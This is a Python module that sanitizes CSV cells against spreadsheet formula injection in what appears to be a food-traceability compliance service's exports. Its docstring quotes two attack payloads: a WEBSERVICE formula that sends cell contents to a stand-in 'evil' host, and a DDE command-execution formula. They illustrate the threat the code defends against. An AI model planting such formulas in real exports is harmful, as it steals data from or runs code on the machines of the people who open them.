"""CSV formula-injection sanitization.

When a CSV exported by this service is opened in Excel, LibreOffice, or
Google Sheets, any cell whose first character is ``=``, ``+``, ``-``,
``@``, ``\\t``, or ``\\r`` is interpreted as a formula and executed on
the viewer's machine. An attacker who can influence any free-text KDE
(e.g. ``product_description``, ``location_name``) can plant
``=WEBSERVICE("http://evil/?x="&A1)`` to exfiltrate neighboring cells or
``=cmd|' /C calc'!A0`` to achieve RCE on older Excel versions. The
attack executes at the *recipient's* workstation — FDA auditor,
operator dashboard, recall reviewer — the exact audience this product
exists to serve.

This module provides :func:`safe_cell`, the single entry point both the
ingestion and compliance exports must call before writing a value into
a CSV row. Every code path downstream of it also enables
``csv.QUOTE_ALL`` so that values containing newlines, quotes, or commas
can't slip past a reader's quoting heuristics.

Related issues: #1081 (ingestion), #1272 (compliance), EPIC-L (#1655).
"""

from __future__ import annotations

import re
from decimal import Decimal
from typing import Iterable, Mapping

# Characters that trigger formula interpretation in Excel / LibreOffice /
# Google Sheets. ``\t`` and ``\r`` bypass some quoting heuristics and are
# treated equivalently.
DANGEROUS_PREFIXES: tuple[str, ...] = ("=", "+", "-", "@", "\t", "\r")


def safe_cell(value: object) -> str:
    """Neutralize a value so a spreadsheet won't treat it as a formula.

    Converts ``value`` to a string and prepends a literal single quote
    when the string starts with a dangerous prefix. Excel renders the
    leading ``'`` as invisible text — the auditor sees the value they
    expect, without the formula side effect.

    ``None`` returns ``""``. Non-string scalars are ``str()``-coerced.
    Round-trip preserved for safe values: ``"Romaine Hearts"`` returns
    unchanged.
    """
    if value is None:
        return ""
    s = str(value)
    if s and s[0] in DANGEROUS_PREFIXES:
        return "'" + s
    return s


# A plain decimal number: optional sign, ASCII digits, optional fraction. No
# exponent, no whitespace, nothing after it. A spreadsheet reads such a cell
# as that number, so a leading ``-`` or ``+`` cannot start a formula.
_PLAIN_NUMBER = re.compile(r"[+-]?(?:[0-9]+(?:\.[0-9]*)?|\.[0-9]+)")


def safe_numeric_cell(value: object) -> str:
    """Render a cell of a numeric column (a quantity, a temperature).

    Use this only for columns whose meaning is a measurement. A number
    (``int``, ``float``, ``Decimal``), or text that is exactly a plain
    decimal number, is written unchanged so ``-18`` stays a sortable number
    and does not become ``'-18``. Any other text goes through
    :func:`safe_cell`.

    ``None`` returns ``""``. Zero is a value and is written as ``0``.
    """
    if value is None:
        return ""
    if isinstance(value, (int, float, Decimal)) and not isinstance(value, bool):
        return str(value)
    text = str(value)
    if _PLAIN_NUMBER.fullmatch(text):
        return text
    return safe_cell(text)


def safe_row(row: Mapping[str, object]) -> dict[str, str]:
    """Apply :func:`safe_cell` to every value in a dict-style row."""
    return {k: safe_cell(v) for k, v in row.items()}


def safe_sequence(seq: Iterable[object]) -> list[str]:
    """Apply :func:`safe_cell` to every value in a list-style row."""
    return [safe_cell(v) for v in seq]


__all__ = ["DANGEROUS_PREFIXES", "safe_cell", "safe_numeric_cell", "safe_row", "safe_sequence"]
